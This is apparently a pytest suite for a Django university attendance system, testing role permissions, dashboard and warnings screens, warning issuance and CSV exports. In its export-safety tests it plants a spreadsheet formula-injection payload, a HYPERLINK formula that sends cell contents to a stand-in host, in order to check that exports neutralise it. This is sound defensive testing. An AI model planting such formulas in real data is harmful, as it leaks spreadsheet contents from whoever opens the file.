"""The three step-7 screens: every matrix cell, and the flows they drive."""

from __future__ import annotations

import csv
import datetime as dt
import io

import pytest
from django.urls import reverse
from django.utils import timezone

from apps.academics.models import ClassSession, Enrollment
from apps.attendance.models import AttendanceRecord, AttendanceWarning
from apps.policy.models import SystemPolicy

Status = AttendanceRecord.Status
Stage = AttendanceWarning.Stage

#: The routes the three screens answer on.
VIEW_ROUTES = ("overview", "analysis", "warnings")
ISSUE_ROUTES = ("warning_bulk_issue",)


def body_of(response) -> str:
    return response.content.decode()


def csv_of(response) -> list[list[str]]:
    return list(csv.reader(io.StringIO(response.content.decode())))


def session_on(course, days_ago: int, start: dt.time = dt.time(10, 0)) -> ClassSession:
    return ClassSession.objects.create(
        course=course,
        session_date=timezone.localdate() - dt.timedelta(days=days_ago),
        start_time=start,
        end_time=(dt.datetime.combine(dt.date.today(), start) + dt.timedelta(hours=2)).time(),
        venue=course.venue,
    )


@pytest.fixture
def history(course, roster, admin_staff):
    """Four students across the policy ladder, from real attendance records.

    The first misses every session (0%, a final-warning case), the second
    misses half (50%, a second-warning case) and the other two miss one
    (75%, exactly on the default threshold rather than below it).
    """
    for position, days in enumerate((28, 21, 14, 7)):
        session = session_on(course, days)
        for index, student in enumerate(roster):
            missed = index == 0 or (index == 1 and position < 2) or (index > 1 and position == 0)
            AttendanceRecord.objects.create(
                session=session,
                student=student,
                status=Status.ABSENT if missed else Status.PRESENT,
                marked_by=admin_staff,
            )
    return roster


# --- The permission matrix, cell by cell ------------------------------------


@pytest.mark.parametrize("role", ["ADMIN", "FACULTY_COORDINATOR"])
@pytest.mark.parametrize("route", VIEW_ROUTES)
@pytest.mark.django_db
def test_the_two_unscoped_roles_reach_every_screen(
    client, staff_factory, current_period, role, route
):
    client.force_login(staff_factory(role=role))

    assert client.get(reverse(route)).status_code == 200


@pytest.mark.parametrize("route", ["analysis", "warnings"])
@pytest.mark.django_db
def test_a_timetable_officer_is_refused_on_analysis_and_warnings(
    client, staff_factory, current_period, route
):
    client.force_login(staff_factory(role="TIMETABLE_OFFICER"))

    assert client.get(reverse(route)).status_code == 403


@pytest.mark.django_db
def test_a_timetable_officer_still_reaches_the_overview(client, staff_factory, current_period):
    client.force_login(staff_factory(role="TIMETABLE_OFFICER"))

    assert client.get(reverse("overview")).status_code == 200


@pytest.mark.django_db
def test_the_refusal_explains_itself(client, staff_factory, current_period):
    client.force_login(staff_factory(role="TIMETABLE_OFFICER"))

    body = body_of(client.get(reverse("warnings")))

    assert "Warnings: view" in body
    assert "Registry Administrator" in body
    assert "Timetable Officer" in body


@pytest.mark.parametrize("route", VIEW_ROUTES)
@pytest.mark.django_db
def test_a_lecturer_reaches_every_screen(client, lecturer, course, roster, route):
    client.force_login(lecturer)

    assert client.get(reverse(route)).status_code == 200


@pytest.mark.parametrize("route", ISSUE_ROUTES)
@pytest.mark.django_db
def test_a_lecturer_cannot_reach_the_issue_routes(client, lecturer, course, roster, history, route):
    client.force_login(lecturer)

    assert client.get(reverse(route)).status_code == 403
    assert client.post(reverse(route)).status_code == 403


@pytest.mark.django_db
def test_a_lecturer_cannot_issue_a_warning_by_url(client, lecturer, roster, history):
    client.force_login(lecturer)
    url = reverse("warning_issue", args=[roster[0].student_id])

    assert client.get(url).status_code == 403
    assert client.post(url).status_code == 403
    assert AttendanceWarning.objects.count() == 0


@pytest.mark.parametrize("route", VIEW_ROUTES)
@pytest.mark.django_db
def test_signing_in_is_required(client, current_period, route):
    response = client.get(reverse(route))

    assert response.status_code == 302
    assert reverse("login") in response.headers["Location"]


@pytest.mark.django_db
def test_a_lecturer_sees_only_their_own_students(
    client, lecturer, course, roster, history, staff_factory, reference_data, student_factory
):
    """Scoping is in the queryset: another faculty's student is simply absent."""
    stranger = staff_factory(role="LECTURER", department=reference_data["department"])
    SystemPolicy.load()
    outsider = student_factory(full_name="Outsider Student")
    from apps.academics.models import Course

    theirs = Course.objects.create(
        code="LAW 201",
        title="Constitutional Law",
        lecturer=stranger,
        semester=course.semester,
        venue="LT 1",
        weekday=2,
        start_time=dt.time(8, 0),
        end_time=dt.time(10, 0),
    )
    Enrollment.objects.create(course=theirs, student=outsider)
    client.force_login(lecturer)

    body = body_of(client.get(reverse("warnings")))

    assert roster[0].full_name in body
    assert "Outsider Student" not in body


# --- The screens' furniture -------------------------------------------------


@pytest.mark.django_db
def test_the_dashboard_matches_the_screenshots_furniture(
    client, admin_staff, course, roster, history
):
    client.force_login(admin_staff)

    body = body_of(client.get(reverse("overview")))

    assert "Attendance at a glance" in body
    assert "Export summary" in body
    for label in ("Present today", "Attendance rate", "Active classes", "Needs attention"):
        assert label in body, label
    assert "Quick actions" in body
    assert "Shortcuts for today" in body
    assert "Record attendance" in body
    assert "Today&#x27;s attendance" in body or "Today's attendance" in body
    assert "Classes in progress" in body
    assert "metric-card--kpi" in body
    assert "is not built yet" not in body


@pytest.mark.django_db
def test_the_dashboard_card_captions_read_the_threshold_out_of_policy(
    client, admin_staff, current_period
):
    policy = SystemPolicy.load()
    policy.at_risk_threshold = 85
    policy.save()
    client.force_login(admin_staff)

    body = body_of(client.get(reverse("overview")))

    assert "Students below 85%" in body
    assert "Students below 75%" not in body


@pytest.mark.django_db
def test_the_trend_chart_labels_every_bar_with_its_value_and_its_time(
    client, admin_staff, course, roster
):
    session = ClassSession.objects.create(
        course=course,
        session_date=timezone.localdate(),
        start_time=dt.time(10, 0),
        end_time=dt.time(12, 0),
        venue=course.venue,
    )
    for student in roster:
        AttendanceRecord.objects.create(
            session=session, student=student, status=Status.PRESENT, marked_by=admin_staff
        )
    client.force_login(admin_staff)

    body = body_of(client.get(reverse("overview")))

    assert "column-chart__value" in body
    assert ">10:00<" in body
    assert "100%" in body
    assert "Current period" in body
    assert "Completed periods" in body


@pytest.mark.django_db
def test_the_analysis_screen_matches_the_screenshots_furniture(
    client, admin_staff, course, roster, history
):
    client.force_login(admin_staff)

    body = body_of(client.get(reverse("analysis")))

    assert "INSIGHTS" in body
    assert "Attendance analysis" in body
    assert "Download analysis" in body
    for label in (
        "Average attendance",
        "Absenteeism",
        "At-risk students",
        "Excused absences",
    ):
        assert label in body, label
    assert "Attendance by course" in body
    assert "Participation health" in body
    assert "Good standing" in body
    assert "Needs support" in body
    assert "threshold" in body
    assert "CSC 214" in body


@pytest.mark.django_db
def test_the_donut_is_never_the_only_representation(client, admin_staff, course, roster, history):
    client.force_login(admin_staff)

    body = body_of(client.get(reverse("analysis")))

    # The arc is hidden geometry; the figures beside it are text.
    assert "donut__arc" in body
    assert "donut__legend" in body
    assert "students above the 75% threshold" in body


@pytest.mark.django_db
def test_the_meters_carry_their_percentage_as_text(client, admin_staff, course, roster, history):
    client.force_login(admin_staff)

    body = body_of(client.get(reverse("analysis")))

    assert 'class="meter__value"' in body
    assert "meter__track" in body


@pytest.mark.django_db
def test_the_warnings_screen_matches_the_screenshots_furniture(
    client, admin_staff, course, roster, history
):
    client.force_login(admin_staff)

    body = body_of(client.get(reverse("warnings")))

    assert "STUDENT SUPPORT" in body
    assert "Attendance warnings" in body
    assert "Export warning list" in body
    assert "Bulk issue warning" in body
    assert "Search student or ID" in body
    assert "All warning stages" in body
    assert "All departments" in body
    for column in ("Student", "Programme", "Attendance", "Last present", "Warning stage"):
        assert f">{column}</th>" in body, column
    # Contact is a sanctioned removal (AGENTS.md section 9.8).
    assert ">Contact<" not in body


@pytest.mark.django_db
def test_the_warnings_screen_keeps_analysis_active_in_the_sidebar(
    client, admin_staff, course, roster, history
):
    client.force_login(admin_staff)

    body = body_of(client.get(reverse("warnings")))

    active = body.split('class="nav-item nav-item--active"')[1]
    assert "Analysis" in active.split("</a>")[0]


@pytest.mark.django_db
def test_the_sidebar_gains_no_warnings_item(client, admin_staff, course, roster, history):
    client.force_login(admin_staff)

    body = body_of(client.get(reverse("warnings")))
    sidebar = body.split('aria-label="Primary"')[1].split("</nav>")[0]

    assert "Attendance warnings" not in sidebar


@pytest.mark.django_db
def test_the_placeholder_views_are_gone():
    from core import views as core_views

    assert core_views.OverviewView.template_name == "overview.html"
    assert core_views.AnalysisView.template_name == "analysis/analysis.html"
    # Step 10 deleted the class itself: nothing is pending any more.
    assert not hasattr(core_views, "PlaceholderView")


# --- Filters and states -----------------------------------------------------


@pytest.mark.django_db
def test_the_warning_list_can_be_searched(client, admin_staff, course, roster, history):
    client.force_login(admin_staff)
    policy = SystemPolicy.load()
    policy.at_risk_threshold = 80
    policy.save()

    body = body_of(client.get(reverse("warnings"), {"q": roster[0].full_name.split()[0]}))

    assert roster[0].full_name in body
    assert roster[1].full_name not in body


@pytest.mark.django_db
def test_filters_that_match_nothing_offer_a_reset(client, admin_staff, course, roster, history):
    client.force_login(admin_staff)

    body = body_of(client.get(reverse("warnings"), {"q": "nobody at all"}))

    assert "No students match these filters" in body
    assert "Reset filters" in body
    assert reverse("warnings") in body


@pytest.mark.django_db
def test_moving_the_threshold_moves_the_whole_screen(client, admin_staff, course, roster, history):
    client.force_login(admin_staff)
    assert body_of(client.get(reverse("warnings"))).count("person__name") == 2

    policy = SystemPolicy.load()
    policy.at_risk_threshold = 80
    policy.save()

    assert body_of(client.get(reverse("warnings"))).count("person__name") == len(roster)


# --- Issuing ----------------------------------------------------------------


@pytest.mark.django_db
def test_the_confirmation_names_the_student_and_the_consequence(
    client, admin_staff, course, roster, history
):
    client.force_login(admin_staff)

    body = body_of(client.get(reverse("warning_issue", args=[roster[0].student_id])))

    assert roster[0].full_name in body
    assert "75% threshold" in body
    assert "btn--danger" in body


@pytest.mark.django_db
def test_confirming_writes_one_warning_and_names_it_back(
    client, admin_staff, course, roster, history
):
    client.force_login(admin_staff)

    response = client.post(reverse("warning_issue", args=[roster[0].student_id]), follow=True)

    warning = AttendanceWarning.objects.get()
    assert warning.student == roster[0]
    assert warning.stage == Stage.FINAL
    assert warning.issued_by == admin_staff
    assert warning.attendance_rate_at_issue == pytest.approx(0.0)
    assert roster[0].full_name in body_of(response)


@pytest.mark.django_db
def test_the_issuer_comes_from_the_session_not_the_form(
    client, admin_staff, staff_factory, course, roster, history
):
    impostor = staff_factory(role="ADMIN")
    client.force_login(admin_staff)

    client.post(
        reverse("warning_issue", args=[roster[0].student_id]),
        {"issued_by": impostor.pk, "stage": Stage.FIRST},
    )

    warning = AttendanceWarning.objects.get()
    assert warning.issued_by == admin_staff
    assert warning.stage == Stage.FINAL


@pytest.mark.django_db
def test_a_student_meeting_the_policy_is_refused(client, admin_staff, course, roster, history):
    client.force_login(admin_staff)

    response = client.post(reverse("warning_issue", args=[roster[2].student_id]), follow=True)

    assert AttendanceWarning.objects.count() == 0
    assert "not below any warning stage" in body_of(response)


@pytest.mark.django_db
def test_bulk_issue_confirms_with_the_exact_count_first(
    client, admin_staff, course, roster, history
):
    """The count is the number of rows that will really change."""
    client.force_login(admin_staff)

    body = body_of(client.get(reverse("warning_bulk_issue")))

    assert "to 2 students?" in body
    assert AttendanceWarning.objects.count() == 0


@pytest.mark.django_db
def test_bulk_issue_writes_one_warning_per_selected_student(
    client, admin_staff, course, roster, history
):
    client.force_login(admin_staff)

    client.post(reverse("warning_bulk_issue"))

    issued = AttendanceWarning.objects.all()
    assert issued.count() == 2
    assert {warning.student for warning in issued} == {roster[0], roster[1]}
    assert {warning.issued_by for warning in issued} == {admin_staff}
    assert {warning.stage for warning in issued} == {Stage.FINAL, Stage.SECOND}


@pytest.mark.django_db
def test_bulk_issue_respects_the_filter_it_was_opened_with(
    client, admin_staff, course, roster, history
):
    client.force_login(admin_staff)

    client.post(f"{reverse('warning_bulk_issue')}?q={roster[1].student_id}")

    assert AttendanceWarning.objects.count() == 1
    assert AttendanceWarning.objects.get().student == roster[1]


@pytest.mark.django_db
def test_an_issued_row_offers_review_rather_than_a_second_warning(
    client, admin_staff, course, roster, history
):
    client.force_login(admin_staff)
    client.post(reverse("warning_issue", args=[roster[0].student_id]))

    body = body_of(client.get(reverse("warnings")))

    assert ">Review</a>" in body
    assert "Final warning" in body


# --- Exports ----------------------------------------------------------------


@pytest.mark.parametrize(
    ("route", "title"),
    [
        ("overview_export", "Attendance summary"),
        ("analysis_export", "Attendance analysis"),
        ("warning_export", "Attendance warnings"),
    ],
)
@pytest.mark.django_db
def test_every_export_carries_the_provenance_header(
    client, admin_staff, course, roster, history, route, title
):
    client.force_login(admin_staff)

    response = client.get(reverse(route))
    rows = csv_of(response)

    assert response["Content-Type"] == "text/csv"
    assert "attachment" in response["Content-Disposition"]
    assert rows[0] == ["Northbridge University"]
    assert rows[1] == ["Report", title]
    labels = [row[0] for row in rows if row]
    for label in ("Period", "Scope", "Generated by", "Generated at"):
        assert label in labels, label
    generated = next(row for row in rows if row and row[0] == "Generated at")
    assert generated[1].startswith(timezone.localdate().isoformat())


@pytest.mark.django_db
def test_the_warning_export_respects_the_active_filters(
    client, admin_staff, course, roster, history
):
    client.force_login(admin_staff)
    policy = SystemPolicy.load()
    policy.at_risk_threshold = 80
    policy.save()

    everything = csv_of(client.get(reverse("warning_export")))
    filtered = csv_of(client.get(reverse("warning_export"), {"q": roster[1].student_id}))

    assert len(everything) > len(filtered)
    assert any(roster[1].student_id in row for row in filtered)
    assert not any(roster[0].student_id in row for row in filtered)


@pytest.mark.django_db
def test_the_export_scope_names_the_lecturer_it_was_run_by(
    client, lecturer, course, roster, history
):
    client.force_login(lecturer)

    rows = csv_of(client.get(reverse("warning_export")))
    scope = next(row for row in rows if row and row[0] == "Scope")

    assert lecturer.full_name in scope[1]


# --- Export safety ----------------------------------------------------------


@pytest.mark.django_db
def test_a_name_that_looks_like_a_formula_is_exported_as_text(
    client, admin_staff, course, roster, history
):
    """A CSV is opened in a spreadsheet, which runs cells beginning `=`.

    Student names are free text somebody typed into the registry, so a name
    entered as a formula must not execute on the machine of whoever opens the
    download. The value is kept in full and prefixed, never stripped.
    """
    hostile = '=HYPERLINK("http://evil.example/?c="&A1,"Click")'
    student = roster[0]
    student.full_name = hostile
    student.save(update_fields=["full_name"])
    client.force_login(admin_staff)

    rows = csv_of(client.get(reverse("warning_export")))
    cell = next(cell for row in rows for cell in row if hostile in cell)

    assert cell == f"'{hostile}"
    assert not any(cell.startswith("=") for row in rows for cell in row)


@pytest.mark.parametrize("route", ["overview_export", "analysis_export", "warning_export"])
@pytest.mark.django_db
def test_no_export_can_emit_a_leading_formula_character(
    client, admin_staff, course, roster, history, route
):
    course.title = "+1 Data Structures"
    course.save(update_fields=["title"])
    policy = SystemPolicy.load()
    policy.institution_name = "@Northbridge University"
    policy.save()
    client.force_login(admin_staff)

    rows = csv_of(client.get(reverse(route)))

    for row in rows:
        for cell in row:
            assert not cell.startswith(("=", "+", "-", "@", "\t", "\r", "\n")), cell
